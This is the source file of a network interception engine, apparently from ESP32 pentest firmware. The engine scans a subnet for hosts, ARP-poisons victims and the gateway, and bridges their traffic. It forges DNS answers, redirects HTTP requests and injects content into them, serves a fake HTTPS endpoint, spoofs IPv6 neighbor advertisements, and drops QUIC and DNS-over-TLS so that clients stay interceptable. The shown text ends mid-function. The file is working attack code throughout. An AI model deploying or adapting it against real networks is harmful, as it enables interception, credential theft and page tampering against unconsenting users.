#include "core/dev/iram_patch.h"
#if !defined(LITE_VERSION)

/**
 * @file net_spoof.cpp
 * @brief Headless ARP / DNS / HTTP interception engine (see net_spoof.h).
 *
 * Layout of the file:
 *   1. state and small helpers (MAC strings, checksums)
 *   2. ethernet frame transmit
 *   3. ARP: build, send, resolve, discovery scan
 *   4. ARP spoof pairs + the service task that keeps them poisoned
 *   5. the layer-2 hook that copies interesting frames into a slot pool
 *   6. the service task body: answer DNS queries / HTTP requests
 *   7. rules, captures and the public API
 *
 * Everything that leaves the radio goes out through esp_wifi_internal_tx() on
 * the *station* interface, so it is encrypted by the hardware with the
 * association key. That is what makes this work on WPA2 (see net_spoof.h).
 *
 * Concurrency: the layer-2 hook runs in the WiFi receive path and must never
 * allocate or block, so it only claims a preallocated slot, copies bytes into
 * it and marks it ready. All real work (frame building, rule matching) happens
 * in the service task. Engine state is guarded by a FreeRTOS mutex, held only
 * for short copies and never across a blocking call.
 */

#include "net_spoof.h"
#include "core/dev/tunables.h" // mitm.arp_restore_on_stop
#include "net_spoof_cert.h"

#include "core/wifi/wifi_common.h"
#include "modules/wifi/wifi_atks.h"
#include <esp_heap_caps.h>
#include <esp_log.h>
#include <globals.h>

#include <WiFi.h>
#include <esp_https_server.h>
#include <esp_netif.h>
#include <esp_netif_net_stack.h>
#include <esp_system.h>
#include <esp_private/wifi.h>
#include <esp_wifi.h>
#include <lwip/etharp.h>
#include <lwip/inet.h>
#include <lwip/netif.h>
#include <lwip/sockets.h>
#include <lwip/tcpip.h>
#include <mbedtls/platform.h>

#include <freertos/FreeRTOS.h>
#include <freertos/semphr.h>
#include <freertos/task.h>

// ===========================================================================
// 1. State and small helpers
// ===========================================================================

/// One queued frame handed from the layer-2 hook to the service task.
struct NetSpoofSlot {
    volatile uint8_t state; // 0 free, 1 filling, 2 ready
    uint8_t kind;           // 0 = DNS query, 1 = HTTP request, 2 = TCP SYN
    uint8_t clientMac[6];
    uint8_t _pad;
    uint32_t srcIp;         // wire order, as seen in the frame
    uint32_t dstIp;         // wire order
    uint16_t srcPort;
    uint16_t dstPort;
    uint32_t seq;
    uint32_t ack;
    uint8_t flags;
    uint16_t payloadLen;    // full L4 payload length on the wire
    uint16_t copyLen;       // bytes actually copied into data
    uint8_t data[NETSPOOF_HOOK_COPY];
};

struct NetSpoofPair {
    IPAddress target;
    IPAddress gateway;
    uint8_t targetMac[6];
    uint8_t gatewayMac[6];
    uint32_t since;
};

 // -- target / pair storage -------------------------------------------------
 // These were fixed arrays in.bss, sized for a handful of hosts. "All devices"
// on a /24 means ~200 pairs, and at 24 B per pair plus 48 B per target that is
// ~17 KB of INTERNAL DRAM - the memory the Wi-Fi/BLE bring-up and the MITM page
// itself have to fit into. Allocate both tables from PSRAM on first use, with a
// small internal fallback so a denied allocation degrades instead of crashing.
// Neither accessor is called from the layer-2 hook.
static NetSpoofTarget *s_targetsMem = nullptr;
static int s_targetsCap = 0;
static NetSpoofTarget s_targetsFallback[16];
static NetSpoofTarget *s_targets() {
    if (s_targetsMem) return s_targetsMem;
    size_t bytes = sizeof(NetSpoofTarget) * NETSPOOF_MAX_TARGETS;
    s_targetsMem = (NetSpoofTarget *)heap_caps_calloc(1, bytes, MALLOC_CAP_SPIRAM);
    if (!s_targetsMem) s_targetsMem = (NetSpoofTarget *)heap_caps_calloc(1, bytes, MALLOC_CAP_8BIT);
    if (s_targetsMem) {
        s_targetsCap = NETSPOOF_MAX_TARGETS;
        return s_targetsMem;
    }
    s_targetsCap = 16;
    Serial.println("[NETSPOOF] target table: no PSRAM, 16-slot fallback");
    return s_targetsFallback;
}

static NetSpoofPair *s_pairsMem = nullptr;
static int s_pairsCap = 0;
static NetSpoofPair s_pairsFallback[8];
static NetSpoofPair *s_pairs() {
    if (s_pairsMem) return s_pairsMem;
    size_t bytes = sizeof(NetSpoofPair) * NETSPOOF_MAX_PAIRS;
    s_pairsMem = (NetSpoofPair *)heap_caps_calloc(1, bytes, MALLOC_CAP_SPIRAM);
    if (!s_pairsMem) s_pairsMem = (NetSpoofPair *)heap_caps_calloc(1, bytes, MALLOC_CAP_8BIT);
    if (s_pairsMem) {
        s_pairsCap = NETSPOOF_MAX_PAIRS;
        return s_pairsMem;
    }
    s_pairsCap = 8;
    Serial.println("[NETSPOOF] pair table: no PSRAM, 8-slot fallback");
    return s_pairsFallback;
}

static int s_targetCount = 0;
static int s_pairCount = 0;
static uint32_t s_arpFrames = 0;
static uint32_t s_arpSince = 0;

static NetSpoofRule s_dnsRules[NETSPOOF_MAX_RULES];
static int s_dnsRuleCount = 0;
static NetSpoofRule s_redirRules[NETSPOOF_MAX_RULES];
static int s_redirCount = 0;
static NetSpoofRule s_injectRules[NETSPOOF_MAX_RULES];
static int s_injectCount = 0;
/// HTML a captive-portal probe is answered with (the `portal` payload line).
static String s_portalPage;

static bool s_dnsActive = false;
static bool s_httpActive = false;
static bool s_httpsActive = false;
// True when the HTTPS endpoint started the DNS responder itself (there were no
// user rules); stopping HTTPS can then stop it again. If DNS was already up, it
// keeps running with the user's rules after HTTPS stops.
static bool s_httpsOwnsDns = false;
static httpd_handle_t s_httpsServer = NULL;
static uint32_t s_dnsQueries = 0;
static uint32_t s_dnsAnswers = 0;

/// Pinned-answer TTL in seconds (`mitm.dns_ttl`), forced to 0 once the engine
/// is stopping so a query already in the queue cannot be cached by a client
/// that is about to get its real resolver back.
static volatile bool s_dnsTtlZero = false;
static uint32_t _dnsPinnedTtl() {
    if (s_dnsTtlZero) return 0;
    bool found = false;
    int32_t v = tuneGetByName("mitm.dns_ttl", &found);
    if (!found) return 5;
    if (v < 0) v = 0;
    if (v > 300) v = 300; // DNS caches clamp large TTLs anyway; keep it sane
    // 32-bit on purpose: this used to be uint8_t, and the 300 s maximum wrapped
    // to 44 s on the wire (caught by tools/tests/t55_mitm_batch.py).
    return (uint32_t)v;
}
// Observe-only (recon) mode: the hook records what a frame says and bridges it
// untouched, so a payload that arms no rule can still show the traffic without
// redirecting anybody. See netspoof_observe_start().
static volatile bool s_observe = false;
static uint32_t s_httpRequests = 0;
static uint32_t s_httpRedirected = 0;
static uint32_t s_httpInjected = 0;
static uint32_t s_httpsRequests = 0;
static uint32_t s_httpsRedirected = 0;
static uint32_t s_httpsInjected = 0;
// 1.4 transport-fallback telemetry. Written from the receive path (both cores)
// as well as the service task; a counter is a statistic, so a lost increment
// during a race is not a bug and an atomic would cost airtime for nothing.
static volatile uint32_t s_quicDropped = 0;
static volatile uint32_t s_dotDropped = 0;
static volatile uint32_t s_svcbSuppressed = 0;
static volatile uint32_t s_ipv6Dropped = 0;
// 1.6 item 1, first step: the IPv6 DNS queries the layer-2 hook drops. A
// phone that resolves over the RA-provided IPv6 resolver never reaches the
// IPv4 answer path (`queries=0` while `ipv6Dropped` climbs); answering it
// needs a UDP/53 reply over IPv6 (whose UDP checksum is mandatory) from the
// board's own link-local address, so this build records the queries.
static volatile uint32_t s_ipv6Dns = 0;
// Queries that were actually answered over IPv6 (the A and the suppressed
// AAAA/SVCB/HTTPS replies below). `ipv6Dns` keeps counting every query seen, so
// a run shows both halves: how much the client asks there and how much the
// engine manages to answer.
static volatile uint32_t s_ipv6Answers = 0;
// Neighbor Advertisements sent to a poisoned client claiming the router's IPv6
// address (1.6). Without one the client's next hop for every IPv6 packet - the
// DNS query included - stays the real router, so the answer path below is only
// reachable when a client happens to address this board directly.
static volatile uint32_t s_ipv6NaSent = 0;

/// True while an MITM rule set is armed and the client must be kept on the
/// IPv4/TCP path this engine can see.
///
/// Every suppression below used to test `s_httpActive || s_httpsActive` on its
/// own. That leaves the classic DNS-only payload (`dns * <ip>`) exposed: a
/// dual-stack client resolves over IPv6 and an HTTP/3 client streams over QUIC
/// without ever asking for a page, so the engine sees `dns=0/0` while the phone
/// happily loads the site. A DNS responder is a rule set too, so it arms the
/// same barrier. Observe-only recon is deliberately excluded - it must stay
/// invisible, which is why `s_observe` is not part of this.
static bool _mitmFallbackGuard() { return s_httpActive || s_httpsActive || s_dnsActive; }

// The capture ring is scratch data (the last eight intercepted frames) and used
 // to sit in.bss: eight entries of ~530 B = 4.2 KB of INTERNAL DRAM for the
// whole boot, which is the memory the Wi-Fi/BLE bring-up and the MITM page
// itself have to fit into. Allocate it from PSRAM on first use instead; the
// internal heap is only the fallback. Called from the service task, never from
// the layer-2 hook, so a one-time heap call is safe here.
static NetSpoofCapture *s_captureRing = nullptr;
static NetSpoofCapture *s_captures() {
    if (s_captureRing == nullptr) {
        size_t bytes = sizeof(NetSpoofCapture) * NETSPOOF_MAX_CAPTURES;
        s_captureRing = (NetSpoofCapture *)heap_caps_malloc(bytes, MALLOC_CAP_SPIRAM);
        if (s_captureRing == nullptr) s_captureRing = (NetSpoofCapture *)heap_caps_malloc(bytes, MALLOC_CAP_8BIT);
    }
    return s_captureRing;
}
static int s_captureCount = 0;      // valid entries, newest at index 0
static uint32_t s_captureTotal = 0; // monotonic; never wraps in practice

static NetSpoofSlot *s_slots = nullptr;
static portMUX_TYPE s_slotMux = portMUX_INITIALIZER_UNLOCKED;

static SemaphoreHandle_t s_mtx = NULL;      // guards pairs / rules / captures
static TaskHandle_t s_svcTask = NULL;
static volatile bool s_svcRun = false;

static netif_input_fn s_prevInput = NULL;
static struct netif *s_hookedNetif = NULL;

static uint8_t s_myMac[6] = {0};
static uint8_t s_bcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

 // -- transparent forwarding ------------------------------------------------
// With the ARP poison up, every frame a victim sends to its "gateway" arrives
// here. Forwarding puts those frames back on the air toward the real gateway
// (and the replies back toward the victim) with the MACs rewritten, which is
// the only way a poisoned client can keep a working internet path: the ESP has
// no NAT/router, so without a bridge a redirected client can never load the
// page it was sent to. That is what turned "redirect to the video" into a dead
// end before (the video host resolved to this board, which cannot fetch it).
static bool s_forwardActive = false;
static uint32_t s_fwdFrames = 0;
static uint32_t s_fwdBytes = 0;
static uint32_t s_fwdDropped = 0;
static uint8_t s_gwMac[6] = {0};
static bool s_gwMacOk = false;

/// Victim IP -> MAC, learned from the frames that pass through.
///
/// A reply from the gateway carries the victim's IP but is addressed to this
/// board's MAC (the gateway's ARP entry for the victim is poisoned), so the
/// destination MAC has to be looked up by IP, not by the frame header.
/// 256 slots in PSRAM, indexed by the last octet of the address: every host on
/// a /24 lands in its own slot, so a lookup is one array read instead of the
/// linear scan the 16-entry table needed - and 16 entries could not hold a
/// 200-victim run at all (replies would have been forwarded to the wrong MAC).
#define NETSPOOF_FWD_PEERS 256
struct NetSpoofPeer {
    uint32_t ip;
    uint8_t mac[6];
    uint16_t _pad;
};
static NetSpoofPeer *s_fwdPeerMem = nullptr;
static portMUX_TYPE s_fwdMux = portMUX_INITIALIZER_UNLOCKED;

/// Called from the control task (start / scan), never from the receive path.
static NetSpoofPeer *s_fwdPeersEnsure() {
    if (s_fwdPeerMem) return s_fwdPeerMem;
    size_t bytes = sizeof(NetSpoofPeer) * NETSPOOF_FWD_PEERS;
    s_fwdPeerMem = (NetSpoofPeer *)heap_caps_calloc(1, bytes, MALLOC_CAP_SPIRAM);
    if (!s_fwdPeerMem) s_fwdPeerMem = (NetSpoofPeer *)heap_caps_calloc(1, bytes, MALLOC_CAP_8BIT);
    return s_fwdPeerMem;
}

static void _fwdPeersClear() {
    NetSpoofPeer *peers = s_fwdPeersEnsure();
    if (!peers) return;
    portENTER_CRITICAL(&s_fwdMux);
    memset(peers, 0, sizeof(NetSpoofPeer) * NETSPOOF_FWD_PEERS);
    portEXIT_CRITICAL(&s_fwdMux);
}

/// Flows whose TCP handshake this board passed straight through to the server.
///
/// Intercepting only the data segment of a bridged flow splits the connection
/// between two TCP stacks: the SYN-ACK the client holds came from the real
/// server, so the sequence numbers of the forged answer do not match and the
/// client sits there until it times out - which is exactly what a real phone did
/// against this engine (a bridged SYN, then an answered HTTP request, then
/// 10 s of nothing). Once a handshake is bridged the rest of that flow is
/// bridged too.
#define NETSPOOF_FLOW_MAX 64
struct NetSpoofFlow {
    uint32_t srcIp;
    uint32_t dstIp;
    uint16_t sport;
    uint16_t dport;
    uint32_t ts;
};
static NetSpoofFlow *s_flows = nullptr;
static portMUX_TYPE s_flowMux = portMUX_INITIALIZER_UNLOCKED;

static int _flowSlot(uint32_t srcIp, uint32_t dstIp, uint16_t sport, uint16_t dport) {
    uint32_t h = srcIp ^ (dstIp << 1) ^ ((uint32_t)sport << 16) ^ dport;
    return (int)(h & (NETSPOOF_FLOW_MAX - 1));
}

static void _flowMark(uint32_t srcIp, uint32_t dstIp, uint16_t sport, uint16_t dport) {
    if (!s_flows) return;
    int i = _flowSlot(srcIp, dstIp, sport, dport);
    portENTER_CRITICAL(&s_flowMux);
    s_flows[i].srcIp = srcIp;
    s_flows[i].dstIp = dstIp;
    s_flows[i].sport = sport;
    s_flows[i].dport = dport;
    s_flows[i].ts = millis();
    portEXIT_CRITICAL(&s_flowMux);
}

static bool _flowBridged(uint32_t srcIp, uint32_t dstIp, uint16_t sport, uint16_t dport) {
    if (!s_flows) return false;
    int i = _flowSlot(srcIp, dstIp, sport, dport);
    bool hit = false;
    portENTER_CRITICAL(&s_flowMux);
    if (s_flows[i].srcIp == srcIp && s_flows[i].dstIp == dstIp && s_flows[i].sport == sport &&
        s_flows[i].dport == dport && (millis() - s_flows[i].ts) < 120000)
        hit = true;
    portEXIT_CRITICAL(&s_flowMux);
    return hit;
}

/// Hosts a redirect points at: they must keep resolving for real, or every
/// redirect to a name would resolve back to this board and loop forever.
#define NETSPOOF_DNS_PASS_MAX 4
static String s_passHosts[NETSPOOF_DNS_PASS_MAX];
static int s_passCount = 0;

// The engine's scratch buffers used to sit in .bss: ~14 KB of internal DRAM
// held for the whole boot, which is the memory BLE bring-up and the updater
// need. Allocate them on first use instead; everything except the TX frame can
// live in PSRAM, and the TX frame (handed to esp_wifi_internal_tx) still asks
// for internal RAM first and falls back to PSRAM only if that fails. The layer-2
// hook path never allocates: _hookInstall() and _svcStart() call
// _buffersEnsure() before they run.
static uint8_t *s_txFrame = nullptr;
static uint8_t *s_l4 = nullptr;
static uint8_t *s_l4b = nullptr;
static uint8_t *s_scratch = nullptr;
static constexpr size_t NETSPOOF_TX_MAX = NETSPOOF_FRAME_MAX + 16;

static void *_spoofCalloc(size_t bytes, bool internalFirst) {
    void *p = nullptr;
    if (internalFirst) p = heap_caps_calloc(1, bytes, MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
    if (!p) p = heap_caps_calloc(1, bytes, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
    if (!p) p = heap_caps_calloc(1, bytes, MALLOC_CAP_8BIT);
    return p;
}

static bool _buffersEnsure() {
    if (s_slots && s_flows && s_l4 && s_l4b && s_scratch && s_txFrame) return true;
    if (!s_slots) s_slots = (NetSpoofSlot *)_spoofCalloc(sizeof(NetSpoofSlot) * NETSPOOF_QUEUE_DEPTH, false);
    if (!s_flows) s_flows = (NetSpoofFlow *)_spoofCalloc(sizeof(NetSpoofFlow) * NETSPOOF_FLOW_MAX, false);
    if (!s_l4) s_l4 = (uint8_t *)_spoofCalloc(NETSPOOF_FRAME_MAX, false);
    if (!s_l4b) s_l4b = (uint8_t *)_spoofCalloc(NETSPOOF_FRAME_MAX, false);
    if (!s_scratch) s_scratch = (uint8_t *)_spoofCalloc(2 * NETSPOOF_FRAME_MAX, false);
    if (!s_txFrame) s_txFrame = (uint8_t *)_spoofCalloc(NETSPOOF_TX_MAX, true);
    if (!s_slots || !s_flows || !s_l4 || !s_l4b || !s_scratch || !s_txFrame) {
        Serial.println("[NETSPOOF] scratch buffer allocation failed");
        return false;
    }
    return true;
}

static uint16_t s_ipId = 0;

static void _lock() {
    if (s_mtx) xSemaphoreTake(s_mtx, portMAX_DELAY);
}
static void _unlock() {
    if (s_mtx) xSemaphoreGive(s_mtx);
}

static void _ensure_mutex() {
    if (!s_mtx) s_mtx = xSemaphoreCreateMutex();
}

static String _macStr(const uint8_t *m) {
    char buf[18];
    snprintf(
        buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X", m[0], m[1], m[2], m[3], m[4], m[5]
    );
    return String(buf);
}

static bool _sameMac(const uint8_t *a, const uint8_t *b) { return memcmp(a, b, 6) == 0; }

static bool _isZeroMac(const uint8_t *m) {
    for (int i = 0; i < 6; i++)
        if (m[i]) return false;
    return true;
}

/// Wire-order 32-bit of an IPAddress (same byte order as the network).
static uint32_t _ip32(const IPAddress &ip) { return (uint32_t)ip; }

 // -- checksums (16-bit ones-complement, fed with wire-order data) ---------

static uint32_t _sum16(const uint8_t *data, size_t len, uint32_t acc) {
    size_t i = 0;
    for (; i + 1 < len; i += 2) acc += ((uint16_t)data[i] << 8) | data[i + 1];
    if (i < len) acc += (uint16_t)data[i] << 8;
    return acc;
}

static uint16_t _finish16(uint32_t acc) {
    while (acc >> 16) acc = (acc & 0xFFFF) + (acc >> 16);
    return (uint16_t)(~acc);
}

static void _put16(uint8_t *p, uint16_t v) {
    p[0] = (uint8_t)(v >> 8);
    p[1] = (uint8_t)(v & 0xFF);
}

static void _put32(uint8_t *p, uint32_t v) {
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)v;
}

/**
 * @brief Read a 32-bit big-endian field into a host-order value.
 *
 * TCP sequence numbers are arithmetic values (the forged ACK is seq + payloadLen),
 * so they have to be read as numbers rather than copied as opaque bytes. Pair this
 * with _put32(), which writes a host-order value back out big-endian.
 */
static uint32_t _rd32(const uint8_t *p) {
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

// ===========================================================================
// 2. Ethernet frame transmit
// ===========================================================================

 // --------------------------------------------------------------------------
// mbedtls allocator: the TLS handshake needs ~32 KB of record buffers, and the
// prebuilt mbedtls in this Arduino build calls plain calloc() (internal RAM)
// because CONFIG_MBEDTLS_EXTERNAL_MEM_ALLOC is off. With the Wi-Fi driver up
// there is not enough internal RAM for that, so mbedtls_ssl_setup() fails with
// ESP_ERR_MBEDTLS_SSL_SETUP_FAILED and every HTTPS connection is reset. Prefer
// PSRAM for large mbedtls blocks and keep small ones internal; free() works for
// both. This is a throwaway server, so the slower PSRAM path is irrelevant.
static void *_nsMbedtlsCalloc(size_t n, size_t size) {
    if (n == 0 || size == 0) return NULL;
    size_t total = n * size;
    if (total / n != size) return NULL;
    void *p = NULL;
    if (total >= 1024) p = heap_caps_calloc(1, total, MALLOC_CAP_SPIRAM | MALLOC_CAP_8BIT);
    if (p == NULL) p = heap_caps_calloc(1, total, MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
    return p;
}

static void _nsMbedtlsFree(void *p) {
    if (p) heap_caps_free(p);
}

static bool s_mbedtlsAllocSet = false;

static void _ensureMbedtlsPsram() {
    if (s_mbedtlsAllocSet) return;
    s_mbedtlsAllocSet = true;
    mbedtls_platform_set_calloc_free(_nsMbedtlsCalloc, _nsMbedtlsFree);
}

static bool _tx(const uint8_t *frame, size_t len) {
    if (len < 14 || len > NETSPOOF_FRAME_MAX) return false;
    if (esp_wifi_internal_tx(WIFI_IF_STA, (void *)frame, (uint16_t)len) != ESP_OK) return false;
    return true;
}

/// Wrap an ethernet header around @p payload and put it on the air.
static bool _txEth(
    const uint8_t dst[6], const uint8_t src[6], uint16_t etherType, const uint8_t *payload, size_t len
) {
    if (!_buffersEnsure() || 14 + len > NETSPOOF_TX_MAX) return false;
    memcpy(s_txFrame, dst, 6);
    memcpy(s_txFrame + 6, src, 6);
    _put16(s_txFrame + 12, etherType);
    memcpy(s_txFrame + 14, payload, len);
    return _tx(s_txFrame, 14 + len);
}

// ===========================================================================
// 3. ARP
// ===========================================================================

#define ARP_OP_REQUEST 1
#define ARP_OP_REPLY 2

/**
 * @brief Send one ARP packet.
 *
 * @param ethDst ethernet destination
 * @param senderMac/senderIp the (possibly forged) ARP sender pair
 * @param targetMac/targetIp the ARP target pair
 */
 // patchable slot mitm_build_frame. The ARP frame builder is
// the hot path of a MITM run; the thunk keeps every call site on the hook.
__attribute__((noinline)) static bool _sendArp(
    const uint8_t ethDst[6], const uint8_t senderMac[6], const uint8_t senderIp[4],
    const uint8_t targetMac[6], const uint8_t targetIp[4], uint16_t opcode, int repeat
) {
    return ((bool (*)(
        const uint8_t *, const uint8_t *, const uint8_t *, const uint8_t *, const uint8_t *, uint16_t, int
    ))vndPatchTarget(VND_SLOT_MITM_BUILD_FRAME))(
        ethDst, senderMac, senderIp, targetMac, targetIp, opcode, repeat
    );
}

/// Lay out one ARP frame and return its length.
///
/// Split out of mitm_build_frame_body so the pre-warm path and the console
/// self-test build exactly the bytes that go on the air.
static size_t _buildArpFrame(
    uint8_t *frame, const uint8_t ethDst[6], const uint8_t senderMac[6], const uint8_t senderIp[4],
    const uint8_t targetMac[6], const uint8_t targetIp[4], uint16_t opcode
) {
    memcpy(frame, ethDst, 6);
    memcpy(frame + 6, s_myMac, 6);
    _put16(frame + 12, 0x0806); // ARP

    uint8_t *arp = frame + 14;
    _put16(arp + 0, 1);      // ethernet
    _put16(arp + 2, 0x0800); // IPv4
    arp[4] = 6;
    arp[5] = 4;
    _put16(arp + 6, opcode);
    memcpy(arp + 8, senderMac, 6);
    memcpy(arp + 14, senderIp, 4);
    memcpy(arp + 18, targetMac, 6);
    memcpy(arp + 24, targetIp, 4);
    return 42;
}

__attribute__((noinline, used)) bool mitm_build_frame_body(
    const uint8_t ethDst[6], const uint8_t senderMac[6], const uint8_t senderIp[4],
    const uint8_t targetMac[6], const uint8_t targetIp[4], uint16_t opcode, int repeat
) {
    uint8_t frame[42];
    _buildArpFrame(frame, ethDst, senderMac, senderIp, targetMac, targetIp, opcode);

    bool any = false;
    for (int i = 0; i < repeat; i++) {
        if (_tx(frame, sizeof(frame))) any = true;
        s_arpFrames++;
        if (repeat > 1) vTaskDelay(pdMS_TO_TICKS(2));
    }
    return any;
}

static struct netif *_staNetif() {
    esp_netif_t *sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    if (!sta) return NULL;
    return (struct netif *)esp_netif_get_netif_impl(sta);
}

bool netspoof_wifi_ready(String &err) {
    if (!wifiConnected || !WiFi.isConnected() || WiFi.status() != WL_CONNECTED) {
        err = "not associated with an access point (connect first: wifi.connect(ssid, pw))";
        return false;
    }
    return true;
}

void netspoof_my_mac(uint8_t mac[6]) {
    if (!wifiConnected) return; // leave mac untouched when the station is down
    esp_wifi_get_mac(WIFI_IF_STA, s_myMac);
    if (mac) memcpy(mac, s_myMac, 6);
}

/// Look an address up in the LwIP ARP table.
static bool _arpTableLookup(const IPAddress &ip, uint8_t mac[6]) {
    struct netif *iface = _staNetif();
    if (!iface) return false;

    ip4_addr_t want = {_ip32(ip)};
    ip4_addr_t *foundIp = NULL;
    eth_addr *foundMac = NULL;
    struct netif *foundNetif = NULL;

    bool ok = false;
    LOCK_TCPIP_CORE();
    for (uint32_t i = 0; i < ARP_TABLE_SIZE; i++) {
        if (!etharp_get_entry(i, &foundIp, &foundNetif, &foundMac)) continue;
        if (!foundIp || !foundMac) continue;
        if (foundIp->addr != want.addr) continue;
        memcpy(mac, foundMac->addr, 6);
        ok = true;
        break;
    }
    UNLOCK_TCPIP_CORE();
    return ok && !_isZeroMac(mac);
}

#include "ping/ping_sock.h"

/// Force an ARP entry with an ICMP echo.
///
/// Some clients answer a ping but drop the bare ARP request lwIP sends on its
/// own (measured on the 2.4 GHz router used for these tests: ARPScanner lists
/// the very same laptop, a single etharp_request for it stays unanswered). A
/// ping goes through the normal outbound path, so lwIP queues its own ARP
/// request, retries it and learns the MAC from the reply.
static volatile bool s_pingDone = false;

static void _pingEndCb(esp_ping_handle_t hdl, void *args) {
    (void)args;
    s_pingDone = true;
    esp_ping_stop(hdl);
    esp_ping_delete_session(hdl);
}

static bool _pingResolveMac(const IPAddress &ip, uint8_t mac[6]) {
    ip_addr_t target;
    target.type = IPADDR_TYPE_V4;
    target.u_addr.ip4.addr = _ip32(ip);

    s_pingDone = false;
    esp_ping_config_t cfg = ESP_PING_DEFAULT_CONFIG();
    cfg.target_addr = target;
    cfg.count = 2;
    cfg.interval_ms = 150;
    cfg.timeout_ms = 400;
    cfg.task_stack_size = 3072;

    esp_ping_callbacks_t cbs = {};
    cbs.cb_args = NULL;
    cbs.on_ping_end = _pingEndCb;

    esp_ping_handle_t handle = NULL;
    if (esp_ping_new_session(&cfg, &cbs, &handle) != ESP_OK) return false;
    if (esp_ping_start(handle) != ESP_OK) {
        esp_ping_delete_session(handle);
        return false;
    }
    uint32_t start = millis();
    while (!s_pingDone && millis() - start < 2000) vTaskDelay(pdMS_TO_TICKS(20));
    if (!s_pingDone) esp_ping_delete_session(handle); // the callback did not run
    return _arpTableLookup(ip, mac);
}

bool netspoof_resolve_mac(const IPAddress &ip, uint8_t mac[6], uint32_t timeoutMs) {
    if (_arpTableLookup(ip, mac)) return true;

    struct netif *iface = _staNetif();
    if (!iface) return false;

    ip4_addr_t target = {_ip32(ip)};
    LOCK_TCPIP_CORE();
    etharp_cleanup_netif(iface);
    UNLOCK_TCPIP_CORE();

    // One request and a silent wait is not enough on Wi-Fi: a client in power
    // save (a laptop with its radio dozing, which is exactly the target of a
    // MITM run) drops the first request and answers a later one. ARPScanner
    // works because its sweep keeps asking for seconds, so ask again every
    // NETSPOOF_ARP_RETRY_MS inside the timeout instead of giving up after one
    // frame. Measured on the 2.4 GHz router used for these tests: a single
    // request resolved the gateway but never the laptop.
    uint32_t start = millis();
    if (timeoutMs < 500) timeoutMs = 500;
    uint32_t lastAsk = 0;
    bool asked = false;
    while (millis() - start < timeoutMs) {
        if (!asked || millis() - lastAsk >= NETSPOOF_ARP_RETRY_MS) {
            LOCK_TCPIP_CORE();
            etharp_request(iface, &target);
            UNLOCK_TCPIP_CORE();
            lastAsk = millis();
            asked = true;
        }
        vTaskDelay(pdMS_TO_TICKS(50));
        if (_arpTableLookup(ip, mac)) return true;
    }

    // Still nothing: ping once. This is the path ARPScanner relies on, and the
    // only one that resolved this network's laptop.
    return _pingResolveMac(ip, mac);
}

bool netspoof_gateway_info(IPAddress &gw, uint8_t mac[6]) {
    esp_netif_t *sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    if (!sta) return false;
    esp_netif_ip_info_t info;
    if (esp_netif_get_ip_info(sta, &info) != ESP_OK) return false;
    if (info.gw.addr == 0) return false;

    gw = IPAddress(info.gw.addr);
    if (_arpTableLookup(gw, mac)) return true;

    // The gateway MAC is usually the AP's BSSID on an infrastructure network.
    wifi_ap_record_t ap;
    if (esp_wifi_sta_get_ap_info(&ap) == ESP_OK) {
        memcpy(mac, ap.bssid, 6);
        return true;
    }
    return false;
}

/**
 * @brief ARP-scan the local subnet, filling the target list.
 *
 * One ARP request is queued per address and the table is drained every
 * ARP_TABLE_SIZE requests, exactly like Bruce's ARPScanner. The wait per
 * address is what bounds the runtime, so the whole scan finishes inside
 * @p timeoutMs even on a /24.
 */
int netspoof_scan_targets(uint32_t timeoutMs, String &err) {
    if (!netspoof_wifi_ready(err)) return -1;

    struct netif *iface = _staNetif();
    if (!iface) {
        err = "station netif not available";
        return -1;
    }

    esp_netif_t *sta = esp_netif_get_handle_from_ifkey("WIFI_STA_DEF");
    esp_netif_ip_info_t info;
    if (esp_netif_get_ip_info(sta, &info) != ESP_OK) {
        err = "could not read the station IP configuration";
        return -1;
    }

    esp_wifi_get_mac(WIFI_IF_STA, s_myMac);

    IPAddress myIp((uint32_t)info.ip.addr);
    IPAddress gwIp((uint32_t)info.gw.addr);
    uint8_t gwMac[6] = {0};
    bool gwMacOk = netspoof_gateway_info(gwIp, gwMac);

    uint32_t myHe = ntohl((uint32_t)myIp);
    uint32_t maskHe = ntohl((uint32_t)IPAddress((uint32_t)info.netmask.addr));
    uint32_t network = ntohl((uint32_t)gwIp) & maskHe;
    uint32_t broadcast = network | (~maskHe);
    uint32_t hosts = broadcast - network - 1;
    if (hosts == 0 || hosts > 65534) {
        err = "unsupported subnet size";
        return -1;
    }

    // Budget: at most ~15 ms per host, capped by the caller's timeout.
    uint32_t perHost = 15;
    uint32_t budget = timeoutMs > 0 ? timeoutMs : 8000;
    uint32_t maxHosts = budget / perHost;
    if (maxHosts < 8) maxHosts = 8;

    s_targetCount = 0;
    NetSpoofTarget *tgt = s_targets();
    int tableCount = 0;
    uint32_t sent = 0;
    uint32_t start = millis();

    LOCK_TCPIP_CORE();
    etharp_cleanup_netif(iface);
    UNLOCK_TCPIP_CORE();

    for (uint32_t ipHe = network + 1; ipHe < broadcast && sent < maxHosts; ipHe++) {
        if (ipHe == myHe || ipHe == ntohl((uint32_t)gwIp)) continue;

        ip4_addr_t target = {htonl(ipHe)};
        LOCK_TCPIP_CORE();
        etharp_request(iface, &target);
        UNLOCK_TCPIP_CORE();
        sent++;
        tableCount++;

        if (tableCount >= ARP_TABLE_SIZE) {
            tableCount = 0;
            // Drain into the target list.
            LOCK_TCPIP_CORE();
            for (uint32_t i = 0; i < ARP_TABLE_SIZE; i++) {
                ip4_addr_t *foundIp = NULL;
                eth_addr *foundMac = NULL;
                struct netif *foundNetif = NULL;
                if (!etharp_get_entry(i, &foundIp, &foundNetif, &foundMac)) continue;
                if (!foundIp || !foundMac) continue;
                if (s_targetCount >= s_targetsCap) break;
                if (_isZeroMac(foundMac->addr)) continue;

                IPAddress hostIp((uint32_t)foundIp->addr);
                bool dup = false;
                for (int d = 0; d < s_targetCount; d++) {
                    if (tgt[d].ip == hostIp) {
                        dup = true;
                        break;
                    }
                }
                if (dup) continue;

                NetSpoofTarget &t = tgt[s_targetCount++];
                t.ip = hostIp;
